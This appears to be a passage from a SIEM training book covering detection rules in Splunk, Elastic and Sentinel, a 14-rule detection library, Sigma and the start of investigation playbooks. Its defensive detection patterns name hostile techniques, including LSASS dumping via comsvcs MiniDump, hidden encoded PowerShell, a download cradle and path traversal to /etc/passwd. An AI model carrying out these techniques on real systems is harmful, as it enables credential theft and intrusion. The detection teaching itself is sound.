| extend Lat = toreal(LocationDetails.geoCoordinates.latitude), Lon = toreal(LocationDetails.geoCoordinates.longitude),
         City = tostring(LocationDetails.city), Outcome = iff(ResultType == "0", "success", "failure")
| summarize count() by City, Lat, Lon, Outcome
// Workbook: Map visualisation, location by Latitude/Longitude, size by count, colour by Outcome
```

Kibana: Maps layer on `source.geo.location` (Section 12.3).

| City | Success | Failure |
|------|--------:|--------:|
| Bengaluru | 32 | 6 |
| **Frankfurt am Main** | 0 | **22** |
| **Amsterdam** | **3** | 0 |
| Mumbai | 2 | 0 |

### Panel 6: Privileged group changes (table)

```spl
index=windows sourcetype=novatech:winsec EventID IN (4728, 4732, 4756)
| table _time host SubjectUserName TargetUserName MemberName
```

```kql
SecurityEvent | where EventID in (4728, 4732, 4756)
| project TimeGenerated, Computer, SubjectUserName, Group = TargetUserName, MemberName
```

```esql
FROM novatech-windows | WHERE event.code IN ("4728", "4732", "4756")
| KEEP @timestamp, host.name, user.name, group.name, winlog.event_data.MemberName
```

Add conditional formatting: a red row when the group is `Domain Admins`, `Enterprise Admins` or `Administrators`.

---

## 12.6 Practice

1. Build a heat map of nginx requests by **hour of day × status code**. Where do the 404s cluster?
2. Create a "Linux server health" panel set: SSH successes vs failures, sudo commands per user, new users created.
3. Add a **dropdown input** for host to your Splunk dashboard and a `{Computer}` parameter to your workbook, and make every panel respect it.
4. Turn the beaconing query (Chapter 10) into a table panel with a drill-down to the firewall events of the selected pair.

### Remember it

| | Splunk | Elastic | Sentinel |
|-|--------|---------|----------|
| Quick chart | Visualization tab after `stats`/`timechart` | Lens / ES\|QL chart in Discover | `\| render timechart` |
| Dashboard | Dashboard Studio (JSON) / Classic (XML) | Kibana dashboard | Workbook |
| Variables | Tokens `$tok$` | Controls + filters | Parameters `{Param}` |
| Shared base query | Base search + post-process / `ds.chain` | Saved search / data view | Query step referenced by others ("merge") |
| Maps | `iplocation` + `geostats` / choropleth | Maps app (geo_point) | Map visualisation (lat/long, country, IP) |
| Ready-made | Splunkbase apps | Integration dashboards + Security app | Content hub workbooks |


<div style="page-break-before: always"></div>

# Chapter 13 — Detection Engineering and Alerting

So far you have **searched**. Now you make the SIEM search **for you**, on a schedule, and raise an alert. This chapter covers how rules work in each SIEM, then gives a **library of 14 NovaTech detections** in all three languages.

---

## 13.1 The detection lifecycle

```
1. IDEA        threat intel, MITRE technique, incident lesson, red-team finding
2. DATA        do we collect the needed logs/fields? (no data = no detection)
3. LOGIC       write the query; decide threshold, window, grouping
4. TEST        run on past data + simulate the attack (Atomic Red Team, Caldera, manual)
5. TUNE        remove false positives (allow-lists, thresholds, context)
6. DEPLOY      schedule, severity, MITRE mapping, entities, runbook link, owner
7. MAINTAIN    track FP rate, re-test after changes, retire dead rules
```

**Detection-as-code:** store rules in Git (YAML/JSON), review them via pull requests, test in CI, and deploy through the API. Splunk ES content (`savedsearches.conf` / ESCU), Elastic's `detection-rules` repo, and Sentinel's **Repositories** feature all support this.

## 13.2 Anatomy of a rule (same in every SIEM)

| Setting | Meaning | Splunk | Elastic | Sentinel |
|---------|---------|--------|---------|----------|
| Query | The logic | SPL | KQL/Lucene/EQL/ES\|QL | KQL |
| Schedule | How often it runs | cron (`*/5 * * * *`) | "Runs every 5m" | Query frequency 5m |
| Lookback | How far back each run looks | `earliest=-15m@m latest=@m` | "Additional look-back" (from: `now-6m`) | Lookup data from last 1h |
| Trigger | When to alert | Number of results > 0 / custom | Any match / threshold | Number of results > 0 |
| Grouping | One alert per…? | Once / for each result | Per document / per group (threshold, suppression) | Event grouping: one alert / per result |
| Suppression | Avoid repeats | Throttle (by field, for period) | Alert suppression (by fields, window) | Suppression (stop running for X after trigger) |
| Severity / risk | Priority | Alert severity, ES urgency, **risk score** (RBA) | Severity + risk score (0–100) | Severity (Informational→High) |
| MITRE | Mapping | Annotations | Threat (tactic/technique) | Tactics & techniques |
| Entities | Who/what | ES identity/asset fields, risk objects | ECS fields (host.name, user.name) | **Entity mapping** (Account, Host, IP, URL, File, Process...) |
| Output | Where it goes | Triggered alerts, **ES finding (notable)**, email, webhook, SOAR | Alerts index, connectors (Slack, Jira, email, webhook) | **Alert → Incident**, automation rules, playbooks |

> **Schedule vs lookback.** Run every 5 min but look back 6–10 min. The overlap covers **ingestion delay**, so late events are not missed. Duplicates are handled by suppression. If the lookback is shorter than the schedule, you get gaps and missed attacks.

---

## 13.3 Creating a rule in each SIEM

### Splunk: alert (any Splunk) and ES detection

**UI:** run the search → **Save As → Alert** → set the title, permissions, **Scheduled** (cron `*/5 * * * *`), time range (`-15m@m` to `@m`), **Trigger: Number of results > 0**, **Trigger: For each result**, **Throttle** on `src` for 60 minutes, **Actions** (add to Triggered Alerts, email, webhook, log event, run a script/SOAR).

**The same rule as config** (`savedsearches.conf`, for example shipped in an app):

```ini
[NT - SSH brute force followed by success]
search = index=linux sourcetype=linux_secure ssh_result=* \
| stats count(eval(ssh_result="Failed")) AS failures count(eval(ssh_result="Accepted")) AS successes \
        values(eval(if(ssh_result="Accepted",user,null()))) AS users BY src host \
| where failures>=20 AND successes>0
description = Many SSH failures and at least one success from the same IP (T1110.001)
enableSched = 1
cron_schedule = */5 * * * *
dispatch.earliest_time = -60m@m
dispatch.latest_time = @m
counttype = number of events
relation = greater than
quantity = 0
alert.digest_mode = 0          # 0 = trigger for each result
alert.track = 1                # show in Triggered Alerts
alert.severity = 5             # 1 debug … 6 fatal
alert.suppress = 1
alert.suppress.fields = src
alert.suppress.period = 1h
action.email = 1
action.email.to = soc@novatech.example
```

**Splunk Enterprise Security** adds:

* **Detections** (formerly *correlation searches*). Their matches create **findings** (formerly *notable events*) shown in **Mission Control / Incident Review** with owner, status, urgency and drill-downs.
* **Risk-Based Alerting (RBA):** rules don't page a human. They add **risk events** (risk object = user/host, score, MITRE). A **risk-incident rule** fires when an entity's total risk crosses a threshold (for example, > 100 in 24 h). This cuts alert volume a lot.
* **Adaptive response actions** (create a ticket, run a SOAR playbook, add a risk score).
* **ESCU** (Enterprise Security Content Update): hundreds of ready detections and analytic stories.

### Elastic Security: detection rules

**UI:** Security → **Rules → Detection rules (SIEM) → Create new rule** → choose a **rule type**:

| Rule type | Use for | NovaTech example |
|-----------|---------|------------------|
| **Custom query** | Any KQL/Lucene match | Word spawning PowerShell |
| **Machine learning** | Anomalies from an ML job | Rare process, unusual login time |
| **Threshold** | Count ≥ N grouped by fields (+ optional cardinality) | ≥ 20 failed logons per source IP |
| **Event correlation (EQL)** | Sequences | Failures → success |
| **Indicator match** | Event field = threat-intel indicator | Firewall dst IP in TI index |
| **New terms** | A value never seen in the history window | First time a user runs `rundll32.exe` |
| **ES\|QL** | Aggregations and calculations | Bytes uploaded per host per hour |

Then: index patterns / data view → query → **Preview** (test on recent data) → name, description, **severity**, **risk score**, MITRE, **investigation guide** (markdown runbook), **schedule** (runs every 5m, additional look-back 1m) → **actions** (connectors) → create and enable. Add **exceptions** (for example, `host.name is WS-RAHUL and process.args : "disk_report.ps1"`) to remove known false positives.

**Elastic prebuilt rules:** 1,000+ rules maintained by Elastic (Rules → *Add Elastic rules*). They are mapped to MITRE and tuned for ECS data from Elastic Agent.

**The same rule through the API** (detection-as-code):

```bash
curl -u elastic:$ES_PASS -X POST "http://localhost:5601/api/detection_engine/rules" \
  -H 'kbn-xsrf: true' -H 'Content-Type: application/json' -d '{
  "name": "NT - SSH brute force (threshold)",
  "description": "20+ failed SSH logins from one source IP",
  "type": "threshold",
  "index": ["novatech-linux"],
  "language": "kuery",
  "query": "system.auth.ssh.event : \"Failed\"",
  "threshold": { "field": ["source.ip"], "value": 20 },
  "interval": "5m", "from": "now-15m",
  "severity": "medium", "risk_score": 47,
  "threat": [{ "framework": "MITRE ATT&CK",
     "tactic": { "id": "TA0006", "name": "Credential Access", "reference": "https://attack.mitre.org/tactics/TA0006/" },
     "technique": [{ "id": "T1110", "name": "Brute Force", "reference": "https://attack.mitre.org/techniques/T1110/" }] }],
  "enabled": true
}'
```

> **Testing rules on old data:** rules only look at recent time (`now-15m`). To test on our March 2026 data, either regenerate the dataset with today's date (`generate_dataset.py --start <yesterday>`) and reload, or use **rule preview** with a wider time range. The same applies to Splunk alerts (run the search manually over the dataset range) and Sentinel (rule wizard → *Test with current data*, lookback up to 14 days).

### Microsoft Sentinel: analytics rules

**UI:** Sentinel → **Analytics → Create → Scheduled query rule** (or start from a **Rule template** installed with a Content hub solution):

1. **General:** name, description, **tactics and techniques**, **severity**, status.
2. **Set rule logic:**
   * **Rule query** (KQL).
   * **Entity mapping:** map columns to entities (`Account` ← `TargetUserName`, `Host` ← `Computer`, `IP` ← `IpAddress`). Entities drive the investigation graph, UEBA and automation.
   * **Custom details** (surface extra columns in the alert) and **alert details** (dynamic alert name/severity from columns).
   * **Query scheduling:** run every 5 min, lookup data from the last 1 h.
   * **Alert threshold:** number of results > 0.
   * **Event grouping:** one alert for all results, or **one alert per result**.
   * **Suppression:** stop running for N hours after an alert.
3. **Incident settings:** create incidents, and **alert grouping** (group related alerts into one incident by matching entities within a time window, for example 5 h).
4. **Automated response:** attach **automation rules** (assign owner, tag, run a playbook).

**Near-real-time (NRT) rules** run every minute with no lookback configuration. Use them for high-value single events (for example, log cleared).

**The same rule as YAML** (the format used in the Azure-Sentinel GitHub repo and Repositories):

```yaml
id: 7b2a5f2e-0d1a-4c5e-9a1e-2f6b8e1c0a01
name: NT - Office application spawned a script interpreter
description: Word/Excel/PowerPoint/Outlook started PowerShell, cmd, wscript, mshta, rundll32 or regsvr32.
severity: High
kind: Scheduled
queryFrequency: 5m
queryPeriod: 15m
triggerOperator: gt
triggerThreshold: 0
tactics: [InitialAccess, Execution]
relevantTechniques: [T1566.001, T1059.001]
query: |
  SecurityEvent
  | where EventID == 4688
  | where ParentProcessName has_any (@"\WINWORD.EXE", @"\EXCEL.EXE", @"\POWERPNT.EXE", @"\OUTLOOK.EXE")
  | where Process in~ ("powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe")
  | project TimeGenerated, Computer, SubjectUserName, ParentProcessName, Process, CommandLine
entityMappings:
  - entityType: Host
    fieldMappings: [{ identifier: HostName, columnName: Computer }]
  - entityType: Account
    fieldMappings: [{ identifier: Name, columnName: SubjectUserName }]
  - entityType: Process
    fieldMappings: [{ identifier: CommandLine, columnName: CommandLine }]
eventGroupingSettings:
  aggregationKind: AlertPerResult
version: 1.0.0
```

---

## 13.4 The NovaTech detection library

Each rule lists its logic, MITRE technique, the query in all three SIEMs, **what it returns on our data**, and **tuning notes**. Elastic is shown as *rule type + query*.

### D1: SSH brute force followed by success
*T1110.001 · Linux auth*

```spl
index=linux sourcetype=linux_secure ssh_result=*
| stats count(eval(ssh_result="Failed")) AS failures count(eval(ssh_result="Accepted")) AS successes
        values(eval(if(ssh_result="Accepted",user,null()))) AS users BY src host
| where failures>=20 AND successes>0
```
**Elastic, EQL rule** (index `novatech-linux`):
```eql
sequence by source.ip with maxspan=30m
  [authentication where event.outcome == "failure"] with runs=20
  [authentication where event.outcome == "success"]
```
```kql
SshAuth
| summarize Failures = countif(SshResult == "Failed"), Successes = countif(SshResult == "Accepted"),
            Users = make_set_if(User, SshResult == "Accepted") by SrcIP, Computer
| where Failures >= 20 and Successes > 0
```
**Returns:** 198.51.100.77 → web-prod-01 (120 failures, users deploy + sysupdate).
**Tune:** exclude vulnerability scanners. Alert at higher severity when `auth_method = password` on servers that should only use keys.

### D2: Windows brute force / password spray from one source
*T1110 · 4625*

```spl
index=windows sourcetype=novatech:winsec EventID=4625
| bin _time span=15m
| stats count AS failures dc(TargetUserName) AS users values(TargetUserName) AS tried BY _time IpAddress host
| where failures>=20 OR users>=5
```
**Elastic, Threshold rule:** query `event.code : "4625"`, group by `source.ip`, threshold ≥ 20. Optional **cardinality** `user.name` ≥ 5 turns it into a spray rule.
```kql
SecurityEvent
| where EventID == 4625
| summarize Failures = count(), Users = dcount(TargetUserName), Tried = make_set(TargetUserName)
            by bin(TimeGenerated, 15m), IpAddress, Computer
| where Failures >= 20 or Users >= 5
```
**Returns:** 198.51.100.150 → WIN-FS01. 22:00 bucket: 43 failures, 6 users. 22:15 bucket: 17 failures, 6 users (caught by the users ≥ 5 condition).
**Tune:** exclude `127.0.0.1` typos. Raise severity when the source is external **and** a 4624 from the same IP follows (combine with D1 logic). Follow-up action: **close the exposed RDP port**.

### D3: Office application spawns a script interpreter
*T1566.001 / T1204.002 / T1059 · 4688 or Sysmon 1*

```spl
index=windows sourcetype=novatech:sysmon EventID=1
    (ParentImage="*\\WINWORD.EXE" OR ParentImage="*\\EXCEL.EXE" OR ParentImage="*\\POWERPNT.EXE" OR ParentImage="*\\OUTLOOK.EXE")
    (Image="*\\powershell.exe" OR Image="*\\cmd.exe" OR Image="*\\wscript.exe" OR Image="*\\cscript.exe"
     OR Image="*\\mshta.exe" OR Image="*\\rundll32.exe" OR Image="*\\regsvr32.exe")
| table _time host User ParentImage Image CommandLine
```
**Elastic, Custom query rule** (Kibana KQL, index `novatech-sysmon`):
```
event.code : "1" and process.parent.name : ("WINWORD.EXE" or "EXCEL.EXE" or "POWERPNT.EXE" or "OUTLOOK.EXE")
and process.name : ("powershell.exe" or "cmd.exe" or "wscript.exe" or "cscript.exe" or "mshta.exe" or "rundll32.exe" or "regsvr32.exe")
```
**KQL:** the YAML rule in 13.3.
**Returns:** WS-ANITA, 09:12:44, WINWORD.EXE → `powershell.exe -nop -w hidden -enc ...`.
**Tune:** few FPs (some add-ins). Allow-list by exact command line and hash, never by process name alone.

### D4: Encoded or hidden PowerShell
*T1059.001, T1027*

```spl
index=windows sourcetype=novatech:winsec EventID=4688 NewProcessName="*\\powershell.exe"
| regex CommandLine="(?i)\s-(e|en|enc|enco\w*)\s+[A-Za-z0-9+/=]{20,}|-w(indowstyle)?\s+hidden"
```
**Elastic, Custom query:** `process.name : "powershell.exe" and process.command_line : (*-enc* or *-EncodedCommand* or *hidden*)`
```kql
SecurityEvent
| where EventID == 4688 and Process =~ "powershell.exe"
| where CommandLine matches regex @"(?i)\s-(e|en|enc|enco\w*)\s+[A-Za-z0-9+/=]{20,}|-w(indowstyle)?\s+hidden"
```
**Returns:** 1 event (Anita).
**Tune:** **do not** alert on `-ExecutionPolicy Bypass` alone. Rahul's `disk_report.ps1` uses it 4 times. Allow-list known admin scripts by path and signer.

### D5: LSASS memory access / dump
*T1003.001 · Sysmon 10 + 4688*

```spl
(index=windows sourcetype=novatech:sysmon EventID=10 TargetImage="*\\lsass.exe" GrantedAccess IN ("0x1FFFFF","0x1010","0x1410","0x143A"))
OR (index=windows sourcetype=novatech:winsec EventID=4688 CommandLine="*comsvcs*MiniDump*")
| table _time host SourceImage TargetImage GrantedAccess CommandLine
```
**Elastic, EQL** (or custom query):
```eql
any where (event.code == "10" and winlog.event_data.TargetImage : "*\\lsass.exe" and
           winlog.event_data.GrantedAccess in ("0x1FFFFF", "0x1010", "0x1410", "0x143A"))
       or (process.command_line : "*comsvcs*MiniDump*")
```
```kql
union
 (Sysmon_CL | where EventID == 10 and TargetImage endswith @"\lsass.exe" and GrantedAccess in~ ("0x1FFFFF","0x1010","0x1410","0x143A")
            | project TimeGenerated, Computer, Actor = SourceImage, Detail = strcat("GrantedAccess=", GrantedAccess)),
 (SecurityEvent | where EventID == 4688 and CommandLine has "comsvcs" and CommandLine has "MiniDump"
            | project TimeGenerated, Computer, Actor = NewProcessName, Detail = CommandLine)
```
**Returns:** 2 rows at 10:05:12 on WS-ANITA (rundll32 → lsass `0x1FFFFF`, and the MiniDump command line).
**Tune:** AV/EDR and backup agents legitimately read LSASS. Allow-list them by signed `SourceImage` path. Treat this as **critical**: it means the attacker has (or will soon have) credentials.

### D6: User added to a privileged group
*T1098 · 4728/4732/4756*

```spl
index=windows sourcetype=novatech:winsec EventID IN (4728, 4732, 4756)
    TargetUserName IN ("Domain Admins", "Enterprise Admins", "Schema Admins", "Administrators", "Account Operators")
| table _time host SubjectUserName TargetUserName MemberName
```
**Elastic, Custom query:** `event.code : ("4728" or "4732" or "4756") and group.name : ("Domain Admins" or "Enterprise Admins" or "Schema Admins" or "Administrators")`
```kql
let PrivGroups = dynamic(["Domain Admins", "Enterprise Admins", "Schema Admins", "Administrators", "Account Operators"]);
SecurityEvent
| where EventID in (4728, 4732, 4756) and TargetUserName in~ (PrivGroups)
| project TimeGenerated, Computer, Actor = SubjectUserName, Group = TargetUserName, MemberName
```
**Returns:** 10:42:55, admin.it added `helpdesk.temp` to **Domain Admins**. (Day 1's `Finance-Users` change is correctly ignored.)
**Tune:** compare against approved change tickets. Better still, make it a **near-real-time** (NRT) rule.

### D7: Security event log cleared
*T1070.001 · 1102 (Security), 104 (System)*

```spl
index=windows sourcetype=novatech:winsec EventID=1102 | table _time host SubjectUserName
```
**Elastic, Custom query:** `event.code : "1102"`
```kql
SecurityEvent | where EventID == 1102 | project TimeGenerated, Computer, SubjectUserName
```
**Returns:** WIN-FS01, 11:52:03, admin.it. **Severity: High, always.** A legitimate reason is rare. Note: once the log is cleared, **the SIEM copy is your only evidence**. That is a key argument for central logging.

### D8: Remote service installation (PsExec-style lateral movement)
*T1569.002 / T1021.002 · 7045 + 4648*

```spl
index=windows sourcetype=novatech:winsec EventID=7045
| eval suspicious = if(match(ServiceName, "(?i)psexe|paexe|remcom|csexec") OR match(ImagePath, "(?i)\\\\admin\\$|\\\\users\\\\public|%temp%|cmd\.exe /c"), "yes", "no")
| table _time host ServiceName ImagePath AccountName suspicious
```
**Elastic, Custom query:** `event.code : "7045" and (service.name : *PSEXE* or winlog.event_data.ImagePath : (*ADMIN$* or *Users\\Public*))`
```kql
Event
| where EventID == 7045
| extend X = parse_xml(EventData)
| mv-apply D = X.EventData.Data on (summarize B = make_bag(bag_pack(tostring(D["@Name"]), tostring(D["#text"]))))
| evaluate bag_unpack(B)
| where ServiceName matches regex @"(?i)psexe|paexe|remcom|csexec" or ImagePath matches regex @"(?i)admin\$|users\\public"
```
**Returns:** WIN-FS01, 10:30:07, `PSEXESVC`. Pair it with **4648** on WS-ANITA (explicit credentials for admin.it → WIN-FS01) and **4624 type 3 NTLM** on WIN-FS01 for the full story.
**Tune:** IT may use PsExec. Allow-list the admin jump hosts (for example, WS-RAHUL) as the **source** of the 4624.

### D9: C2 beaconing (scheduled hunt, runs hourly over 24 h)
*T1071.001*

Use the Chapter 10.4 queries (Splunk `streamstats`, KQL `prev()`).
**Elastic:** an **ML** rule (prebuilt beaconing / rare-destination jobs) or an ES|QL rule on average gap (approximate).
**Returns:** 10.10.2.21 → 192.0.2.50:443 (jitter 0.046), plus the SSH brute-force tool (jitter 0).
**Tune:** allow-list update services, NTP and monitoring agents (they are periodic by design). Require external destinations and conns ≥ 50.

### D10: Large outbound upload (exfiltration)
*T1041 / T1567 · firewall*

```spl
index=network sourcetype=novatech:fw action=allow NOT dst_ip=10.0.0.0/8
| bin _time span=1h
| stats sum(bytes_out) AS bytes_out dc(dst_ip) AS dests values(dst_ip) AS dst BY _time src_ip
| where bytes_out > 500*1024*1024
| eval GB = round(bytes_out/1024/1024/1024, 2)
```
**Elastic, ES|QL rule:**
```esql
FROM novatech-firewall
| WHERE event.action == "allow" AND NOT CIDR_MATCH(destination.ip, "10.0.0.0/8")
| STATS bytes_out = SUM(source.bytes), dests = VALUES(destination.ip) BY source.ip, hour = BUCKET(@timestamp, 1 hour)
| WHERE bytes_out > 524288000
| EVAL GB = ROUND(bytes_out / 1073741824.0, 2)
```
```kql
CommonSecurityLog
| where DeviceAction == "allow" and not(ipv4_is_private(DestinationIP))
| summarize BytesOut = sum(SentBytes), Dests = make_set(DestinationIP) by bin(TimeGenerated, 1h), SourceIP
| where BytesOut > 500 * 1024 * 1024
| extend GB = round(BytesOut / 1073741824.0, 2)
```
**Returns:** 10.10.2.21, hour 11:00, **1.72 GB** to 192.0.2.80.
**Tune:** backups and cloud sync (OneDrive, Google Drive) are the usual FPs. Allow-list known destinations by IP range/FQDN, or use a per-host baseline (Chapter 8.7) instead of a fixed number.

### D11: DNS tunnelling
*T1071.004 / T1048*

```spl
index=network sourcetype=novatech:dns
| eval reg_domain = mvjoin(mvindex(split(query, "."), -2, -1), "."), qlen = len(query)
| bin _time span=1h
| stats count dc(query) AS unique_names avg(qlen) AS avg_len BY _time client_ip reg_domain
| where unique_names > 50 AND avg_len > 40
```
**Elastic, ES|QL rule:**
```esql
FROM novatech-dns
| EVAL qlen = LENGTH(dns.question.name)
| STATS unique_names = COUNT_DISTINCT(dns.question.name), avg_len = AVG(qlen)
        BY source.ip, dns.question.registered_domain, hour = BUCKET(@timestamp, 1 hour)
| WHERE unique_names > 50 AND avg_len > 40
```
```kql
DnsEvents
| extend RegDomain = strcat_array(array_slice(split(Name, "."), -2, -1), "."), QLen = strlen(Name)
| summarize UniqueNames = dcount(Name), AvgLen = avg(QLen) by bin(TimeGenerated, 1h), ClientIP, RegDomain
| where UniqueNames > 50 and AvgLen > 40
```
**Returns:** 10.10.2.21 → `cloudsync-dns.net`, 300 unique names, average length 67.2.
**Tune:** CDNs and security products (for example, AV cloud lookups) generate long, unique sub-domains. Allow-list them.

### D12: Entra ID password spray and impossible travel
*T1110.003 / T1078.004*

```spl
index=cloud sourcetype=novatech:signin ResultType IN (50126, 50034, 50053)
| bin _time span=1h
| stats count dc(UserPrincipalName) AS users values(UserAgent) AS ua BY _time IPAddress
| where users >= 10
```
**Elastic, Threshold rule:** query `event.outcome : "failure"`, group by `source.ip`, threshold ≥ 10 with **cardinality** `user.name` ≥ 10.
```kql
SigninLogs
| where ResultType in ("50126", "50034", "50053")
| summarize Attempts = count(), Users = dcount(UserPrincipalName), UA = make_set(UserAgent) by bin(TimeGenerated, 1h), IPAddress
| where Users >= 10
```
**Returns:** 198.51.100.200, 22 users, `python-requests`.
**Impossible travel:** schedule the Chapter 10.8 query hourly → anita.sharma (Bengaluru → Amsterdam, ≈8,660 km/h). In real Sentinel, **Entra ID Protection** and **UEBA** also raise "atypical travel" alerts.

### D13: Threat-intel match (network + DNS)
*Various*

**Splunk:** the 11.2 lookup query as a scheduled alert (ES has built-in *Threat Activity Detected*).
**Elastic, Indicator match rule:** source index `novatech-firewall`, query `*`, indicator index `novatech-threatintel`, indicator query `indicator_type : "ip"`, mapping `destination.ip` **MATCHES** `indicator`.
**Sentinel:** built-in **"TI map IP entity to CommonSecurityLog"** templates, or the 11.2 KQL with `_GetWatchlist()`.
**Returns:** 192.0.2.50 (167 conns from WS-ANITA **and web-prod-01**), 192.0.2.80 (12). DNS version: `cdn-update-svc.com`, `cloudsync-dns.net`.
**Tune:** expire old indicators (IPs get reused). Weight the alert by indicator confidence.

### D14: Successful web attack
*T1190*

```spl
index=web sourcetype=access_combined status=200
| eval u = urldecode(uri)
| where like(u, "%../%") OR match(u, "(?i)/etc/(passwd|shadow)|win\.ini")
| table _time clientip uri status bytes useragent
```
**Elastic, Custom query:** `http.response.status_code : 200 and url.original : (*../* or *passwd* or *win.ini*)`
```kql
NginxAccess
| where Status == 200
| extend U = url_decode(Uri)
| where U has "../" or U matches regex @"(?i)/etc/(passwd|shadow)|win\.ini"
```
**Returns:** `/download?file=../../../etc/passwd` → 200, 2,847 bytes, from 198.51.100.23.
Companion rule: **> 10 HTTP 500s from one IP with SQL keywords** (sqlmap: 19 errors).
**Tune:** a scanner that only gets 404s is **noise**. Alert on **success** (200 + sensitive file, unusual response size) or on repeated server errors.

### Bonus: linux user created from a remote session (D15) and "everything at once" (D16)

* `index=linux process=useradd OR process=usermod` → `sysupdate` created and added to `sudo` (02:27). Elastic: `event.action : "user_created"`. KQL: `Syslog | where ProcessName in ("useradd","usermod")`.
* **Correlation of many weak signals** is what RBA (Splunk), entity risk scoring (Elastic) and Fusion/incident grouping (Sentinel) do. On our data, WS-ANITA/anita.sharma would collect D3 + D4 + D5 + D9 + D10 + D11 + D12 → one high-risk incident instead of seven separate alerts.

---

## 13.5 Sigma: write once, convert to any SIEM

**Sigma** is an open, YAML-based detection format, a vendor-neutral way to share rules (thousands are in the SigmaHQ repository).

```yaml
title: Office Application Spawning Script Interpreter
id: 438025f9-5856-4663-83f7-52f878a70a50
status: test
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith: ['\WINWORD.EXE', '\EXCEL.EXE', '\POWERPNT.EXE', '\OUTLOOK.EXE']
  selection_child:
    Image|endswith: ['\powershell.exe', '\cmd.exe', '\wscript.exe', '\cscript.exe', '\mshta.exe', '\rundll32.exe', '\regsvr32.exe']
  condition: selection_parent and selection_child
falsepositives: [Rare legitimate Office add-ins]
level: high
tags: [attack.execution, attack.t1059.001, attack.initial_access, attack.t1566.001]
```

Convert it with **sigma-cli** (pySigma):

```bash
pip install sigma-cli
sigma plugin install splunk elasticsearch kusto
sigma convert -t splunk  -p splunk_windows        office_child.yml   # → SPL
sigma convert -t esql    -p ecs_windows           office_child.yml   # → ES|QL
sigma convert -t eql     -p ecs_windows           office_child.yml   # → EQL
sigma convert -t kusto   -p microsoft_xdr         office_child.yml   # → KQL (Defender/Sentinel tables)
```

The **pipeline** (`-p`) maps Sigma's generic field names (`Image`, `ParentImage`) to each SIEM's fields (`process.executable` in ECS, `FolderPath` in Defender ...). You still review and tune the output. Mentioning Sigma in an interview shows that you think in **portable detection logic**, not one tool.

---

## 13.6 Tuning and alert fatigue

| Technique | Example |
|-----------|---------|
| Allow-list known-good | Exclude WS-RAHUL's `disk_report.ps1` by path and signer |
| Raise thresholds or narrow windows | 20 failures in 15 min instead of 5 in 1 h |
| Add context to the logic | Only external source IPs; only privileged groups; only servers |
| Severity by asset/user criticality | Same alert = Medium on a laptop, Critical on a DC (assets lookup) |
| Suppression/throttling | One alert per source IP per hour |
| Aggregate into incidents | Sentinel alert grouping, Elastic suppression, Splunk RBA |
| Measure | Track per-rule TP/FP counts and time-to-close. Retire or rework rules with > 90% FP |

**Never** "tune" by disabling a noisy rule without a replacement, and never allow-list a whole host or user unless you are certain.

---

## 13.7 Response automation (SOAR)

| | Splunk | Elastic | Sentinel |
|-|--------|---------|----------|
| Engine | **Splunk SOAR** (playbooks, apps for 300+ tools) + ES adaptive response | **Connectors/actions** (Slack, Teams, Jira, ServiceNow, webhook) + **Elastic Defend response actions** (isolate host, kill process) + external SOAR (Tines, Shuffle) | **Automation rules** (triage logic) + **Playbooks** (Azure Logic Apps with 1,000+ connectors) |
| Typical playbook | Enrich IP (VirusTotal) → block on firewall → open ticket | Alert → Slack message + Jira case, isolate endpoint | Incident created → enrich entities → post to Teams → **disable user in Entra ID** / **isolate machine in Defender** / add IP to a named location |

**Example Sentinel flow for D12 (password spray):**

```
Automation rule: IF analytics rule = "NT - Entra password spray" THEN
   set severity High, assign to "Identity L2", run playbook "Block-IP-ConditionalAccess"
Playbook (Logic App):
   trigger: Microsoft Sentinel incident → get IP entities → add to Entra "Blocked IPs" named location
   → comment on incident → post to Teams channel #soc-alerts
```

### Remember it

```
Splunk    Save As Alert (cron + time range + trigger + throttle + actions) | ES: detection → finding, RBA
Elastic   Rule types: query, threshold, EQL, ES|QL, indicator match, new terms, ML | exceptions, suppression
Sentinel  Analytics: scheduled / NRT | entity mapping | alert → incident | automation rules + playbooks
All       schedule ≤ lookback, MITRE mapping, severity by context, test → tune → measure, Sigma for portability
```


<div style="page-break-before: always"></div>

# Chapter 14 — Investigation Playbooks: Working the NovaTech Incident

Chapter 13 built the alarms. This chapter is the **analyst's job after an alarm fires**: triage, scope, a timeline, containment, and a report. You will solve the full NovaTech incident step by step in all three SIEMs. This is the chapter to rehearse before an interview. "Walk me through how you'd investigate X" is the most common L1 interview question.

---

## 14.1 The triage method (use it for every alert)

```
1. READ the alert      What fired? Which rule, which entities (user, host, IP)? Severity?
2. VALIDATE            Look at the raw events. Is the logic right? Is it a known false positive?
3. CONTEXT             Who is the user (role, VIP?), what is the host (server? DC?), is the IP internal, known, in TI?
4. SCOPE (pivot)       What else did this user/host/IP do ±1 h, ±24 h? Other hosts with the same IOC?
5. DECIDE              True positive / benign true positive / false positive. Escalate or close, with notes.
6. DOCUMENT            Timeline, evidence (queries + results), IOCs, actions taken, recommendation.
```

**Verdict words used in SOCs:**

| Verdict | Meaning | NovaTech example |
|---------|---------|------------------|
| **True positive (TP)** | Malicious, rule worked | Word → encoded PowerShell on WS-ANITA |
| **Benign true positive (BTP)** | Rule logic is right, but the activity is allowed | Rahul's `disk_report.ps1` with `-ExecutionPolicy Bypass` |
| **False positive (FP)** | Rule matched something it shouldn't | 4625 from `127.0.0.1` (users typing a wrong password at the lock screen) |
| **False negative (FN)** | Attack happened, no alert | The 192.0.2.66:4444 attempts, if you only alert on allowed traffic |

**The 5 W's to answer in every ticket:** *Who* (user/account), *What* (action, process, file), *When* (first/last seen, UTC), *Where* (host, IP, app), *How/Why* (technique, root cause).

---

## 14.2 Mini-playbooks by alert type

Use these as checklists. Each step is one query you already know from earlier chapters.

### Brute force / password spray
1. Count failures and **distinct users** by source IP (brute force = 1 user many passwords; spray = many users few passwords).
2. Is the source internal or external? In TI? Geo/ASN?
3. **Any success from that IP?** (the most important question) → 4624/`Accepted`/ResultType 0.
4. If yes: what did that session do next (processes, sudo, new users, outbound connections)?
5. Contain: block the IP, reset/lock the account, close the exposed service, enforce MFA/keys.

### Phishing → malware execution
1. Parent-child chain from the Office app (4688/Sysmon 1).
2. Decode the command line (base64 → `IEX (New-Object Net.WebClient)...`).
3. Network: DNS queries and connections from the host right after execution.
4. Files dropped (Sysmon 11), persistence (Sysmon 13 Run keys, 4698 scheduled tasks, 7045 services).
5. Scope: same file hash, domain or IP on other hosts? Same email to other users?
6. Contain: isolate the host, block the domain/IP/hash, reset the user's password and **revoke sessions**.

